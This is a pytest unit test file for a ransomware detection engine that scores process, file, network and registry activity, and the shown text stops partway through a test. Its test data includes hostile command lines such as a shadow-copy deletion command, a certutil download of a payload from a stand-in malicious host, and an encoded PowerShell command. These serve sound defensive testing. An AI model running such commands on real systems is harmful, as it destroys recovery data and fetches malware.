"""
Unit tests for DetectionEngine and ProcessTree
"""
import sys
import os

# Add parent directory to path for imports
sys.path.insert(0, os.path.abspath(os.path.join(os.path.dirname(__file__), '..')))

# Enable pytest-asyncio plugin
pytest_plugins = ('pytest_asyncio',)

import pytest
import asyncio
from datetime import datetime, timedelta
from collections import deque
from unittest.mock import Mock, AsyncMock, patch, MagicMock

from backend.controller.detection_engine import DetectionEngine, ProcessTree, ProcessNode, RuleMatch
from backend.core.message_broker import MessageBroker
from backend.core.event import Event, EventType
from backend.monitors.filesystem_monitor import FilesystemMonitor
from backend.monitors.network_monitor import NetworkMonitor
from backend.monitors.process_monitor import ProcessMonitor
from backend.monitors.registery_monitor import RegistryMonitor
from backend.core.detection_rules import DetectionRule


class TestProcessTree:
    """Test ProcessTree data structure"""

    def test_add_process(self):
        """Test adding a process to the tree"""
        tree = ProcessTree()
        node = tree.add_process(pid=1234, ppid=100, name="test.exe", path="C:\\test.exe", auto_fill_parents=False)

        assert node.pid == 1234
        assert node.ppid == 100
        assert node.name == "test.exe"
        assert node.path == "C:\\test.exe"
        assert tree.get_process(1234) == node

    def test_parent_child_relationship(self):
        """Test parent-child linking"""
        tree = ProcessTree()
        parent = tree.add_process(pid=100, ppid=None, name="parent.exe", auto_fill_parents=False)
        child = tree.add_process(pid=200, ppid=100, name="child.exe", auto_fill_parents=False)

        assert 200 in parent.children
        assert tree.get_parent(200) == parent
        assert child in tree.get_children(100)

    def test_orphaned_process(self):
        """Test handling of orphaned processes"""
        tree = ProcessTree()
        # Add child before parent (orphaned initially)
        child = tree.add_process(pid=200, ppid=100, name="child.exe", auto_fill_parents=False)
        parent = tree.add_process(pid=100, ppid=None, name="parent.exe", auto_fill_parents=False)

        # Should be linked now
        assert 200 in parent.children
        assert tree.get_parent(200) == parent

    def test_get_descendants(self):
        """Test getting all descendants"""
        tree = ProcessTree()
        parent = tree.add_process(pid=100, ppid=None, name="parent.exe", auto_fill_parents=False)
        child1 = tree.add_process(pid=200, ppid=100, name="child1.exe", auto_fill_parents=False)
        child2 = tree.add_process(pid=300, ppid=100, name="child2.exe", auto_fill_parents=False)
        grandchild = tree.add_process(pid=400, ppid=200, name="grandchild.exe", auto_fill_parents=False)

        descendants = tree.get_descendants(100)
        assert len(descendants) == 3
        assert child1 in descendants
        assert child2 in descendants
        assert grandchild in descendants

    def test_get_ancestors(self):
        """Test getting all ancestors"""
        tree = ProcessTree()
        root = tree.add_process(pid=100, ppid=None, name="root.exe", auto_fill_parents=False)
        parent = tree.add_process(pid=200, ppid=100, name="parent.exe", auto_fill_parents=False)
        child = tree.add_process(pid=300, ppid=200, name="child.exe", auto_fill_parents=False)

        ancestors = tree.get_ancestors(300)
        assert len(ancestors) == 2
        assert parent == ancestors[0]
        assert root == ancestors[1]

    def test_remove_process(self):
        """Test removing a process"""
        tree = ProcessTree()
        parent = tree.add_process(pid=100, ppid=None, name="parent.exe", auto_fill_parents=False)
        child = tree.add_process(pid=200, ppid=100, name="child.exe", auto_fill_parents=False)

        tree.remove_process(200)
        assert tree.get_process(200) is None
        assert 200 not in parent.children

    def test_prune_inactive(self):
        """Test pruning inactive processes"""
        tree = ProcessTree()
        node1 = tree.add_process(pid=100, ppid=None, name="active.exe", auto_fill_parents=False)
        node2 = tree.add_process(pid=200, ppid=None, name="inactive.exe", auto_fill_parents=False)

        # Mark node2 as inactive and old
        node2.is_active = False
        node2.last_activity_time = datetime.now() - timedelta(seconds=400)

        removed_count = tree.prune_inactive(ttl_seconds=300)
        assert removed_count == 1
        assert tree.get_process(100) is not None
        assert tree.get_process(200) is None

    def test_enforce_max_nodes(self):
        """Test enforcing maximum node count"""
        tree = ProcessTree()

        # Add 15 processes
        for i in range(15):
            node = tree.add_process(pid=1000+i, ppid=None, name=f"process{i}.exe", auto_fill_parents=False)
            node.last_activity_time = datetime.now() - timedelta(seconds=i*10)

        # Enforce max of 10 nodes
        removed = tree.enforce_max_nodes(max_nodes=10)
        assert removed == 5
        assert len(tree.get_all_processes()) == 10


class TestProcessNode:
    """Test ProcessNode tracking"""

    def test_node_creation(self):
        """Test creating a process node"""
        node = ProcessNode(
            pid=1234,
            ppid=100,
            name="test.exe",
            path="C:\\test.exe",
            creation_time=datetime.now()
        )

        assert node.pid == 1234
        assert node.ppid == 100
        assert node.files_created == 0
        assert node.suspicion_score == 0.0
        assert node.threat_level == "Low"

    def test_activity_tracking(self):
        """Test tracking file operations"""
        node = ProcessNode(pid=1234, ppid=100, name="test.exe", path="C:\\test.exe", creation_time=datetime.now())

        # Simulate file operations
        node.files_created += 5
        node.files_deleted += 10
        node.high_entropy_files += 3
        node.suspicion_score += 25.0

        assert node.files_created == 5
        assert node.files_deleted == 10
        assert node.high_entropy_files == 3
        assert node.suspicion_score == 25.0

    def test_network_tracking(self):
        """Test tracking network operations"""
        node = ProcessNode(pid=1234, ppid=100, name="test.exe", path="C:\\test.exe", creation_time=datetime.now())

        node.external_ips_contacted.add("192.168.1.1")
        node.external_ips_contacted.add("10.0.0.1")
        node.network_uploads_bytes = 10485760  # 10 MB

        assert len(node.external_ips_contacted) == 2
        assert node.network_uploads_bytes == 10485760

    def test_crypto_library_tracking(self):
        """Test tracking loaded crypto libraries"""
        node = ProcessNode(pid=1234, ppid=100, name="test.exe", path="C:\\test.exe", creation_time=datetime.now())

        node.crypto_libraries_loaded.add("libeay32.dll")
        node.crypto_libraries_loaded.add("libcrypto-1_1.dll")

        assert len(node.crypto_libraries_loaded) == 2
        assert "libeay32.dll" in node.crypto_libraries_loaded


class TestDetectionEngine:
    """Test DetectionEngine core functionality"""

    @pytest.fixture
    def mock_broker(self):
        """Create a mock message broker"""
        broker = Mock(spec=MessageBroker)
        broker.subscribe = AsyncMock()
        broker.publish = AsyncMock()
        return broker

    @pytest.fixture
    def detection_engine(self, mock_broker):
        """Create a DetectionEngine instance with mock broker"""
        engine = DetectionEngine(mock_broker)
        return engine

    def test_detection_engine_initialization(self, detection_engine):
        """Test DetectionEngine initializes correctly"""
        assert detection_engine is not None
        assert detection_engine.process_tree is not None
        assert len(detection_engine._rules) > 0
        assert detection_engine.thresholds is not None

    def test_detection_thresholds(self, detection_engine):
        """Test detection threshold configuration"""
        # Check default thresholds exist
        assert hasattr(detection_engine.thresholds, 'rapid_encryption_file_count')
        assert hasattr(detection_engine.thresholds, 'high_entropy_threshold')
        assert hasattr(detection_engine.thresholds, 'mass_deletion_threshold')
        assert hasattr(detection_engine.thresholds, 'suspicion_score_alert_threshold')

    def test_initialize_detection_rules(self, detection_engine):
        """Test that all detection rules are initialized"""
        rules = detection_engine._rules

        # Verify critical rules
        assert 'rapid_file_encryption' in rules
        assert 'pre_encryption_exfiltration' in rules
        assert 'recovery_system_tampering' in rules
        assert 'ransom_note_creation' in rules

        # Verify rule objects are DetectionRule enum members
        assert isinstance(rules['rapid_file_encryption'], type(DetectionRule.RAPID_FILE_ENCRYPTION))


class TestFilesystemEventHandling:
    """Test filesystem event handling"""

    @pytest.fixture
    def mock_broker(self):
        broker = Mock(spec=MessageBroker)
        broker.subscribe = AsyncMock()
        broker.publish = AsyncMock()
        return broker

    @pytest.fixture
    def detection_engine(self, mock_broker):
        return DetectionEngine(mock_broker)

    @pytest.mark.asyncio
    async def test_handle_high_entropy_file_creation(self, detection_engine):
        """Test handling high entropy file creation"""
        tree = detection_engine.process_tree
        node = tree.add_process(pid=1234, ppid=100, name="malware.exe", path="C:\\temp\\malware.exe", auto_fill_parents=False)

        initial_score = node.suspicion_score

        details = {
            'file_path': 'C:\\Users\\test\\document.encrypted',
            'entropy': 7.9
        }

        event = self._create_mock_event(FilesystemMonitor.task_name, FilesystemMonitor.ActivityTypes.FILE_CREATION, details, 1234)

        await detection_engine._handle_filesystem_event(node, FilesystemMonitor.ActivityTypes.FILE_CREATION, details, event)

        assert node.high_entropy_files == 1
        assert node.suspicion_score > initial_score

    @pytest.mark.asyncio
    async def test_handle_shadow_copy_deletion(self, detection_engine):
        """Test detection of shadow copy deletion"""
        tree = detection_engine.process_tree
        node = tree.add_process(pid=1234, ppid=100, name="ransomware.exe", auto_fill_parents=False)

        details = {}
        event = self._create_mock_event(FilesystemMonitor.task_name, "ShadowCopyDeleted", details, 1234)

        await detection_engine._handle_filesystem_event(node, "ShadowCopyDeleted", details, event)

        assert node.has_shadow_copy_deletion is True
        assert node.suspicion_score >= 25.0

    @pytest.mark.asyncio
    async def test_handle_ransom_note_creation(self, detection_engine):
        """Test detection of ransom note creation"""
        tree = detection_engine.process_tree
        node = tree.add_process(pid=1234, ppid=100, name="ransomware.exe", auto_fill_parents=False)

        details = {'file_path': 'C:\\Users\\test\\README_DECRYPT.txt'}
        event = self._create_mock_event(FilesystemMonitor.task_name, "RansomNoteCreated", details, 1234)

        await detection_engine._handle_filesystem_event(node, "RansomNoteCreated", details, event)

        assert node.has_ransom_note_created is True
        assert node.suspicion_score >= 30.0

    @pytest.mark.asyncio
    async def test_handle_ransomware_extension_detection(self, detection_engine):
        """Test detection of ransomware file extensions"""
        tree = detection_engine.process_tree
        node = tree.add_process(pid=1234, ppid=100, name="malware.exe", auto_fill_parents=False)

        details = {'file_path': 'C:\\Users\\test\\file.locked'}
        event = self._create_mock_event(FilesystemMonitor.task_name, FilesystemMonitor.ActivityTypes.FILE_CREATION, details, 1234)

        await detection_engine._handle_filesystem_event(node, FilesystemMonitor.ActivityTypes.FILE_CREATION, details, event)

        assert '.locked' in node.file_extensions_modified
        assert node.suspicion_score >= 15.0

    def _create_mock_event(self, provider, activity, details, process_id):
        """Helper to create mock events"""
        event = Mock(spec=Event)
        event.get_type.return_value = EventType.MONITOR
        event.get_provider.return_value = provider
        event.get_payload.return_value = {
            'process_id': process_id,
            'process_name': 'test.exe',
            'activity': activity,
            'details': details
        }
        event.metadata = Mock()
        event.metadata.timestamp = datetime.now()
        return event


class TestNetworkEventHandling:
    """Test network event handling"""

    @pytest.fixture
    def mock_broker(self):
        broker = Mock(spec=MessageBroker)
        broker.subscribe = AsyncMock()
        broker.publish = AsyncMock()
        return broker

    @pytest.fixture
    def detection_engine(self, mock_broker):
        return DetectionEngine(mock_broker)

    @pytest.mark.asyncio
    async def test_handle_tor_connection(self, detection_engine):
        """Test detection of Tor network connections"""
        tree = detection_engine.process_tree
        node = tree.add_process(pid=1234, ppid=100, name="suspicious.exe", auto_fill_parents=False)

        initial_score = node.suspicion_score

        details = {
            'remote_ip': '192.168.1.100',
            'remote_port': 9050,  # Tor port
            'local_port': 54321
        }

        event = self._create_mock_event(details, 1234)

        await detection_engine._handle_network_event(node, NetworkMonitor.ActivityTypes.TCP_CONNECT, details, event)

        assert node.suspicion_score >= initial_score + 25.0

    @pytest.mark.asyncio
    async def test_handle_large_data_upload(self, detection_engine):
        """Test detection of large data uploads"""
        tree = detection_engine.process_tree
        node = tree.add_process(pid=1234, ppid=100, name="exfiltrator.exe", auto_fill_parents=False)

        details = {
            'remote_ip': '203.0.113.100',
            'remote_port': 443,
            'size': 15000000  # 15 MB
        }

        event = self._create_mock_event(details, 1234)

        await detection_engine._handle_network_event(node, NetworkMonitor.ActivityTypes.TCP_SEND, details, event)

        assert node.network_uploads_bytes == 15000000
        assert node.suspicion_score > 0

    @pytest.mark.asyncio
    async def test_handle_port_scanning(self, detection_engine):
        """Test detection of port scanning activity"""
        tree = detection_engine.process_tree
        node = tree.add_process(pid=1234, ppid=100, name="scanner.exe", auto_fill_parents=False)

        details = {
            'remote_ip': '192.168.1.100',
            'remote_port': 445,
            'suspicious_indicators': ['port_scan'],
            'is_suspicious': True
        }

        event = self._create_mock_event(details, 1234)

        await detection_engine._handle_network_event(node, NetworkMonitor.ActivityTypes.TCP_CONNECT, details, event)

        assert node.suspicion_score >= 20.0

    @pytest.mark.asyncio
    async def test_handle_c2_beaconing(self, detection_engine):
        """Test detection of C2 beaconing"""
        tree = detection_engine.process_tree
        node = tree.add_process(pid=1234, ppid=100, name="malware.exe", auto_fill_parents=False)

        details = {
            'remote_ip': '203.0.113.50',
            'remote_port': 8080,
            'suspicious_indicators': ['high_frequency'],
            'is_suspicious': True
        }

        event = self._create_mock_event(details, 1234)

        await detection_engine._handle_network_event(node, NetworkMonitor.ActivityTypes.TCP_CONNECT, details, event)

        assert node.suspicion_score >= 15.0

    def _create_mock_event(self, details, process_id):
        """Helper to create mock network events"""
        event = Mock(spec=Event)
        event.get_type.return_value = EventType.MONITOR
        event.get_provider.return_value = "NetworkMonitor"
        event.get_payload.return_value = {
            'process_id': process_id,
            'process_name': 'test.exe',
            'details': details
        }
        event.metadata = Mock()
        event.metadata.timestamp = datetime.now()
        return event


class TestProcessEventHandling:
    """Test process event handling"""

    @pytest.fixture
    def mock_broker(self):
        broker = Mock(spec=MessageBroker)
        broker.subscribe = AsyncMock()
        broker.publish = AsyncMock()
        return broker

    @pytest.fixture
    def detection_engine(self, mock_broker):
        return DetectionEngine(mock_broker)

    @pytest.mark.asyncio
    async def test_handle_process_creation_with_elevation(self, detection_engine):
        """Test handling process creation with elevated privileges"""
        tree = detection_engine.process_tree
        node = tree.add_process(pid=1234, ppid=100, name="elevated.exe", auto_fill_parents=False)

        details = {
            'command_line': 'C:\\temp\\elevated.exe',
            'integrity_level': 'High',
            'hashes': 'SHA256=abc123'
        }

        event = self._create_mock_event(details, 1234)

        await detection_engine._handle_process_event(node, ProcessMonitor.ActivityTypes.PROCESS_CREATION, details, event)

        assert node.has_elevated_privileges is True
        assert node.integrity_level == 'High'

    @pytest.mark.asyncio
    async def test_handle_obfuscated_command_line(self, detection_engine):
        """Test detection of obfuscated command lines"""
        tree = detection_engine.process_tree
        node = tree.add_process(pid=1234, ppid=100, name="powershell.exe", auto_fill_parents=False)

        # Simulate obfuscated PowerShell command
        details = {
            'command_line': 'powershell.exe -encodedcommand JABzAD0ATgBlAHcALQBPAGIAagBlAGMAdAA='
        }

        event = self._create_mock_event(details, 1234)

        # Mock the obfuscation detection
        with patch.object(detection_engine, '_is_obfuscated_command_line', return_value=True):
            await detection_engine._handle_process_event(node, ProcessMonitor.ActivityTypes.PROCESS_CREATION, details, event)

        assert node.uses_obfuscated_command_line is True
        assert node.suspicion_score >= 15.0

    @pytest.mark.asyncio
    async def test_handle_crypto_library_load(self, detection_engine):
        """Test detection of crypto library loading"""
        tree = detection_engine.process_tree
        node = tree.add_process(pid=1234, ppid=100, name="suspicious.exe", auto_fill_parents=False)

        details = {
            'module_name': 'libeay32.dll',
            'module_path': 'C:\\temp\\libeay32.dll',
            'is_signed': False,
            'is_crypto_library': True,
            'signature_status': 'Unavailable'
        }

        event = self._create_mock_event(details, 1234)

        await detection_engine._handle_process_event(node, ProcessMonitor.ActivityTypes.MODULE_LOAD, details, event)

        assert 'libeay32.dll' in node.crypto_libraries_loaded

    @pytest.mark.asyncio
    async def test_handle_process_termination(self, detection_engine):
        """Test handling process termination"""
        tree = detection_engine.process_tree
        node = tree.add_process(pid=1234, ppid=100, name="test.exe", auto_fill_parents=False)
        node.is_active = True

        details = {'utc_time': datetime.now()}
        event = self._create_mock_event(details, 1234)

        await detection_engine._handle_process_event(node, ProcessMonitor.ActivityTypes.PROCESS_TERMINATION, details, event)

        assert node.is_active is False
        assert node.termination_time is not None

    def _create_mock_event(self, details, process_id):
        """Helper to create mock process events"""
        event = Mock(spec=Event)
        event.get_type.return_value = EventType.MONITOR
        event.get_provider.return_value = ProcessMonitor.task_name
        event.get_payload.return_value = {
            'process_id': process_id,
            'process_name': 'test.exe',
            'details': details
        }
        event.metadata = Mock()
        event.metadata.timestamp = datetime.now()
        return event


class TestRegistryEventHandling:
    """Test registry event handling"""

    @pytest.fixture
    def mock_broker(self):
        broker = Mock(spec=MessageBroker)
        broker.subscribe = AsyncMock()
        broker.publish = AsyncMock()
        return broker

    @pytest.fixture
    def detection_engine(self, mock_broker):
        return DetectionEngine(mock_broker)

    @pytest.mark.asyncio
    async def test_handle_persistence_registry_modification(self, detection_engine):
        """Test detection of persistence registry modifications"""
        tree = detection_engine.process_tree
        node = tree.add_process(pid=1234, ppid=100, name="malware.exe", auto_fill_parents=False)

        initial_score = node.suspicion_score

        details = {
            'target_object': 'HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Malware'
        }

        event = self._create_mock_event(details, 1234)

        await detection_engine._handle_registry_event(node, "RegistryValueSet", details, event)

        assert node.suspicion_score >= initial_score + 20.0

    @pytest.mark.asyncio
    async def test_handle_wallpaper_registry_modification(self, detection_engine):
        """Test detection of wallpaper registry changes"""
        tree = detection_engine.process_tree
        node = tree.add_process(pid=1234, ppid=100, name="ransomware.exe", auto_fill_parents=False)

        initial_score = node.suspicion_score

        details = {
            'target_object': 'HKCU\\Control Panel\\Desktop\\Wallpaper'
        }

        event = self._create_mock_event(details, 1234)

        await detection_engine._handle_registry_event(node, "RegistryValueSet", details, event)

        assert node.suspicion_score >= initial_score + 15.0

    @pytest.mark.asyncio
    async def test_handle_defender_tampering(self, detection_engine):
        """Test detection of Windows Defender tampering"""
        tree = detection_engine.process_tree
        node = tree.add_process(pid=1234, ppid=100, name="malware.exe", auto_fill_parents=False)

        initial_score = node.suspicion_score

        details = {
            'target_object': 'HKLM\\Software\\Microsoft\\Windows Defender\\DisableAntiSpyware'
        }

        event = self._create_mock_event(details, 1234)

        await detection_engine._handle_registry_event(node, "RegistryValueSet", details, event)

        assert node.suspicion_score >= initial_score + 30.0

    def _create_mock_event(self, details, process_id):
        """Helper to create mock registry events"""
        event = Mock(spec=Event)
        event.get_type.return_value = EventType.MONITOR
        event.get_provider.return_value = RegistryMonitor.task_name
        event.get_payload.return_value = {
            'process_id': process_id,
            'process_name': 'test.exe',
            'details': details
        }
        event.metadata = Mock()
        event.metadata.timestamp = datetime.now()
        return event


class TestDetectionRules:
    """Test detection rule logic"""

    @pytest.fixture
    def mock_broker(self):
        broker = Mock(spec=MessageBroker)
        broker.subscribe = AsyncMock()
        broker.publish = AsyncMock()
        return broker

    @pytest.fixture
    def detection_engine(self, mock_broker):
        return DetectionEngine(mock_broker)

    @pytest.mark.asyncio
    async def test_check_rapid_file_encryption(self, detection_engine):
        """Test rapid file encryption detection rule"""
        tree = detection_engine.process_tree
        node = tree.add_process(pid=1234, ppid=100, name="ransomware.exe", auto_fill_parents=False)

        # Simulate rapid encryption
        node.high_entropy_files = 25
        node.file_extensions_modified = {'doc', 'pdf', 'jpg', 'txt', 'xlsx'}
        node.crypto_libraries_loaded.add('libeay32.dll')

        # Add file write timestamps for rate calculation
        now = datetime.now()
        for i in range(30):
            node.file_write_timestamps.append(now - timedelta(seconds=i*0.5))

        result = await detection_engine._check_rapid_file_encryption(node, datetime.now())
        assert result is True

    @pytest.mark.asyncio
    async def test_check_pre_encryption_exfiltration(self, detection_engine):
        """Test pre-encryption exfiltration detection"""
        tree = detection_engine.process_tree
        node = tree.add_process(pid=1234, ppid=100, name="ransomware.exe", auto_fill_parents=False)

        # Simulate data exfiltration followed by encryption
        node.network_uploads_bytes = 200 * 1024 * 1024  # 200 MB
        node.high_entropy_files = 10
        node.external_ips_contacted.add('203.0.113.100')

        result = await detection_engine._check_pre_encryption_exfiltration(node, datetime.now())
        assert result is True

    @pytest.mark.asyncio
    async def test_check_recovery_system_tampering(self, detection_engine):
        """Test recovery system tampering detection"""
        tree = detection_engine.process_tree
        node = tree.add_process(pid=1234, ppid=100, name="malware.exe", auto_fill_parents=False)

        # Simulate shadow copy deletion
        node.has_shadow_copy_deletion = True

        result = await detection_engine._check_recovery_system_tampering(node, datetime.now())
        assert result is True

    @pytest.mark.asyncio
    async def test_check_recovery_system_tampering_vssadmin(self, detection_engine):
        """Test detection of vssadmin delete shadows command"""
        tree = detection_engine.process_tree
        node = tree.add_process(pid=1234, ppid=100, name="cmd.exe", auto_fill_parents=False)

        node.command_line = 'vssadmin delete shadows /all /quiet'

        result = await detection_engine._check_recovery_system_tampering(node, datetime.now())
        assert result is True

    @pytest.mark.asyncio
    async def test_check_dropper_payload_execution(self, detection_engine):
        """Test dropper payload execution detection"""
        tree = detection_engine.process_tree
        parent = tree.add_process(pid=1000, ppid=None, name="dropper.exe", auto_fill_parents=False)
        child = tree.add_process(pid=2000, ppid=1000, name="payload.exe", auto_fill_parents=False)

        # Child is unsigned and shows rapid encryption
        child.is_signed = False
        child.high_entropy_files = 15
        child.suspicion_score = 70

        result = await detection_engine._check_dropper_payload_execution(parent, datetime.now())
        assert result is True

    @pytest.mark.asyncio
    async def test_check_process_identity_spoofing(self, detection_engine):
        """Test process identity spoofing detection"""
        tree = detection_engine.process_tree
        node = tree.add_process(
            pid=1234,
            ppid=100,
            name="svchost.exe",
            path="C:\\temp\\svchost.exe",  # Wrong path!
            auto_fill_parents=False
        )

        result = await detection_engine._check_process_identity_spoofing(node, datetime.now())
        assert result['detected'] is True
        assert 'details' in result

    @pytest.mark.asyncio
    async def test_check_ransom_note_creation(self, detection_engine):
        """Test ransom note creation detection"""
        tree = detection_engine.process_tree
        node = tree.add_process(pid=1234, ppid=100, name="ransomware.exe", auto_fill_parents=False)

        node.has_ransom_note_created = True

        result = await detection_engine._check_ransom_note_creation(node, datetime.now())
        assert result is True

    @pytest.mark.asyncio
    async def test_check_lotl_tool_abuse_powershell(self, detection_engine):
        """Test detection of PowerShell abuse"""
        tree = detection_engine.process_tree
        node = tree.add_process(pid=1234, ppid=100, name="powershell.exe", auto_fill_parents=False)

        node.command_line = 'powershell.exe -encodedcommand JABzAD0ATgBlAHcALQBPAGIAagBlAGMAdAA='

        result = await detection_engine._check_lotl_tool_abuse(node, datetime.now())
        assert result['detected'] is True
        assert 'details' in result

    @pytest.mark.asyncio
    async def test_check_lotl_tool_abuse_certutil(self, detection_engine):
        """Test detection of certutil abuse"""
        tree = detection_engine.process_tree
        node = tree.add_process(pid=1234, ppid=100, name="certutil.exe", auto_fill_parents=False)

        node.command_line = 'certutil.exe -urlcache -f http://malicious.com/payload.exe'

        result = await detection_engine._check_lotl_tool_abuse(node, datetime.now())
        assert result['detected'] is True
        assert 'details' in result

    @pytest.mark.asyncio
    async def test_check_lotl_tool_abuse_git_not_flagged(self, detection_engine):
        """Test that legitimate Git commands are not flagged as LOTL abuse"""
        tree = detection_engine.process_tree
        node = tree.add_process(pid=1234, ppid=100, name="git.exe", auto_fill_parents=False)

        # Real Git command that was triggering false positive
        node.command_line = 'git.exe -c core.quotepath=false -c log.showSignature=false reflog --max-count 50 --grep-reflog checkout: --'

        result = await detection_engine._check_lotl_tool_abuse(node, datetime.now())
        assert result['detected'] is False, "Git.exe should not be flagged as LOTL abuse"

    @pytest.mark.asyncio
    async def test_check_lotl_tool_abuse_developer_tools_excluded(self, detection_engine):
        """Test that legitimate developer tools are excluded from LOTL detection"""
        tree = detection_engine.process_tree

        # Test various developer tools
        developer_tools = [
            ("node.exe", "node.exe server.js --port 3000"),
            ("python.exe", "python.exe -m pip install requests"),
            ("docker.exe", "docker.exe run -d nginx"),
            ("code.exe", "code.exe --install-extension ms-python.python"),
        ]

        for tool_name, cmd_line in developer_tools:
            node = tree.add_process(pid=1234, ppid=100, name=tool_name, auto_fill_parents=False)
            node.command_line = cmd_line

            result = await detection_engine._check_lotl_tool_abuse(node, datetime.now())
            assert result['detected'] is False, f"{tool_name} should not be flagged as LOTL abuse"

    @pytest.mark.asyncio
    async def test_check_tor_connection_activity(self, detection_engine):
        """Test Tor connection detection"""
        tree = detection_engine.process_tree
        node = tree.add_process(pid=1234, ppid=100, name="malware.exe", auto_fill_parents=False)

        # Create mock network event with Tor port
        event = Mock(spec=Event)
        event.get_payload.return_value = {
            'details': {'remote_port': 9050}
        }
        event.metadata = Mock()
        event.metadata.timestamp = datetime.now()

        node.network_operations.append(event)

        result = await detection_engine._check_tor_connection_activity(node, datetime.now())
        assert result is True

    @pytest.mark.asyncio
    async def test_check_multiport_probing_activity(self, detection_engine):
        """Test port scanning detection"""
        tree = detection_engine.process_tree
        node = tree.add_process(pid=1234, ppid=100, name="scanner.exe", auto_fill_parents=False)

        # Create mock network events for port scanning
        now = datetime.now()
        for port in range(20, 100):  # Scan many ports
            event = Mock(spec=Event)
            event.get_payload.return_value = {
                'details': {
                    'remote_port': port,
                    'suspicious_indicators': []
                }
            }
            event.metadata = Mock()
            event.metadata.timestamp = now - timedelta(seconds=(100-port)*0.5)
            node.network_operations.append(event)

        result = await detection_engine._check_multiport_probing_activity(node, datetime.now())
        assert result is True

    def test_no_duplicate_rule_matches(self, detection_engine):
        """Test that duplicate rule matches are not added to the list"""
        tree = detection_engine.process_tree
        node = tree.add_process(pid=1234, ppid=100, name="ransomware.exe", auto_fill_parents=False)

        # Add the same rule match multiple times
        details1 = {'file_path': 'C:\\test1.encrypted', 'entropy': 7.9}
        details2 = {'file_path': 'C:\\test2.encrypted', 'entropy': 7.8}
        details3 = {'file_path': 'C:\\test3.encrypted', 'entropy': 7.95}

        detection_engine._add_rule_match(node, 'rapid_file_encryption', details1)
        assert len(node.matched_rules) == 1
        assert node.matched_rules[0].rule.rule_id == detection_engine._rules['rapid_file_encryption'].rule_id

        # Try to add the same rule again with different details
        detection_engine._add_rule_match(node, 'rapid_file_encryption', details2)
        assert len(node.matched_rules) == 1  # Should still be 1, not 2
        assert node.matched_rules[0].details == details2  # Details should be updated

        # Try to add the same rule a third time
        detection_engine._add_rule_match(node, 'rapid_file_encryption', details3)
        assert len(node.matched_rules) == 1  # Should still be 1, not 3
        assert node.matched_rules[0].details == details3  # Details should be updated again

        # Add a different rule to verify we can still add different rules
        detection_engine._add_rule_match(node, 'ransom_note_creation', {'file_path': 'README.txt'})
        assert len(node.matched_rules) == 2  # Now should be 2

        # Verify both rules are present
        rule_ids = [match.rule.rule_id for match in node.matched_rules]
        assert detection_engine._rules['rapid_file_encryption'].rule_id in rule_ids
        assert detection_engine._rules['ransom_note_creation'].rule_id in rule_ids


class TestModuleSuspicionAnalysis:
    """Test module suspicion analysis"""

    @pytest.fixture
    def mock_broker(self):
        broker = Mock(spec=MessageBroker)
        broker.subscribe = AsyncMock()
        broker.publish = AsyncMock()
        return broker

    @pytest.fixture
    def detection_engine(self, mock_broker):
        return DetectionEngine(mock_broker)

    def test_analyze_module_suspicion_temp_location(self, detection_engine):
        """Test suspicion analysis for modules loaded from temp"""
        tree = detection_engine.process_tree
        node = tree.add_process(pid=1234, ppid=100, name="test.exe", auto_fill_parents=False)

        result = detection_engine._analyze_module_suspicion(
            process_node=node,
            module_name='malicious.dll',
            module_path='C:\\Users\\test\\AppData\\Local\\Temp\\malicious.dll',
            is_signed=False,
            signature_status='Unavailable',
            signature=''
        )

        assert result['is_suspicious'] is True
        assert 'temp' in ' '.join(result['reasons']).lower()

    def test_analyze_module_suspicion_crypto_library(self, detection_engine):
        """Test suspicion analysis for unsigned crypto library"""
        tree = detection_engine.process_tree
        node = tree.add_process(pid=1234, ppid=100, name="malware.exe", auto_fill_parents=False)
        node.high_entropy_files = 10

        result = detection_engine._analyze_module_suspicion(
            process_node=node,
            module_name='libeay32.dll',
            module_path='C:\\temp\\libeay32.dll',
            is_signed=False,
            signature_status='Unavailable',
            signature=''
        )

        assert result['is_suspicious'] is True
        assert result['suspicion_weight'] > 10.0

    def test_analyze_module_suspicion_invalid_signature(self, detection_engine):
        """Test suspicion analysis for module with invalid signature"""
        tree = detection_engine.process_tree
        node = tree.add_process(pid=1234, ppid=100, name="test.exe", auto_fill_parents=False)

        result = detection_engine._analyze_module_suspicion(
            process_node=node,
            module_name='suspicious.dll',
            module_path='C:\\Program Files\\App\\suspicious.dll',
            is_signed=False,
            signature_status='Invalid',
            signature=''
        )

        assert result['is_suspicious'] is True
        assert 'invalid signature' in result['reasons']

    def test_should_skip_alert_due_to_parent(self, detection_engine):
        """Test that child process alerts are skipped when parent has higher/equal threat alert"""
        tree = detection_engine.process_tree

        # Create parent process with Critical alert
        parent = tree.add_process(pid=1000, ppid=None, name="parent.exe", auto_fill_parents=False)
        parent.threat_level = "Critical"
        parent.alert_generated = True
        parent.alert_threat_level = "Critical"

        # Create child process with High threat level
        child = tree.add_process(pid=2000, ppid=1000, name="child.exe", auto_fill_parents=False)
        child.threat_level = "High"

        # Child alert should be skipped because parent has Critical alert
        should_skip = detection_engine._should_skip_alert_due_to_parent(child)
        assert should_skip is True

        # Create another child with Critical level - should also be skipped (equal level)
        child2 = tree.add_process(pid=3000, ppid=1000, name="child2.exe", auto_fill_parents=False)
        child2.threat_level = "Critical"
        should_skip2 = detection_engine._should_skip_alert_due_to_parent(child2)
        assert should_skip2 is True

        # Create grandchild with Medium - should be skipped due to grandparent
        grandchild = tree.add_process(pid=4000, ppid=2000, name="grandchild.exe", auto_fill_parents=False)
        grandchild.threat_level = "Medium"
        should_skip3 = detection_engine._should_skip_alert_due_to_parent(grandchild)
        assert should_skip3 is True

    def test_should_not_skip_alert_for_higher_threat_child(self, detection_engine):
        """Test that child process with HIGHER threat level than parent still generates alert"""
        tree = detection_engine.process_tree

        # Create parent process with Medium alert
        parent = tree.add_process(pid=1000, ppid=None, name="parent.exe", auto_fill_parents=False)
        parent.threat_level = "Medium"
        parent.alert_generated = True
        parent.alert_threat_level = "Medium"

        # Create child process with Critical threat level (higher than parent)
        child = tree.add_process(pid=2000, ppid=1000, name="child.exe", auto_fill_parents=False)
        child.threat_level = "Critical"

        # Child alert should NOT be skipped because it has higher threat level
        should_skip = detection_engine._should_skip_alert_due_to_parent(child)
        assert should_skip is False

    def test_should_not_skip_alert_when_no_parent_alert(self, detection_engine):
        """Test that alert is not skipped when parent has no alert"""
        tree = detection_engine.process_tree

        # Create parent process without alert
        parent = tree.add_process(pid=1000, ppid=None, name="parent.exe", auto_fill_parents=False)
        parent.threat_level = "Low"
        parent.alert_generated = False

        # Create child process with High threat level
